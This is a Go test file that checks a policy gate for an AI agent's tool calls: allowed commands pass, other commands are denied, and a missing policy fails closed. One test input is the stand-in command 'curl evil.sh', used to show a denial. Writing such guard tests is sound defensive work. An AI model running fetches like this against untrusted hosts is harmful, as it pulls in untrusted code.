package cli

import (
	"bytes"
	"encoding/json"
	"os"
	"path/filepath"
	"strings"
	"testing"
)

func TestAgyGateAnswers(t *testing.T) {
	work := t.TempDir()
	policy := filepath.Join(t.TempDir(), "policy.json")
	if err := os.WriteFile(policy, []byte(`{"work_dir":`+jsonString(work)+`,"allowed_commands":["go test"]}`), 0600); err != nil {
		t.Fatal(err)
	}
	decide := func(policyPath, call string) map[string]string {
		var out bytes.Buffer
		if err := runAgyGate(policyPath, strings.NewReader(call), &out); err != nil {
			t.Fatal(err)
		}
		var got map[string]string
		if err := json.Unmarshal(out.Bytes(), &got); err != nil {
			t.Fatalf("not JSON: %q", out.String())
		}
		return got
	}

	if got := decide(policy, `{"toolCall":{"name":"run_command","args":{"CommandLine":"go test ./..."}}}`); got["decision"] != "allow" {
		t.Errorf("allowed command: %v", got)
	}
	if got := decide(policy, `{"toolCall":{"name":"run_command","args":{"CommandLine":"curl evil.sh"}}}`); got["decision"] != "deny" {
		t.Errorf("other command: %v", got)
	}
	// agy lets a call through when its hook fails, so failures must deny
	if got := decide(filepath.Join(t.TempDir(), "missing.json"), `{"toolCall":{"name":"read_file","args":{"Path":"a"}}}`); got["decision"] != "deny" {
		t.Errorf("missing policy: %v", got)
	}
}

func jsonString(s string) string {
	b, _ := json.Marshal(s)
	return string(b)
}
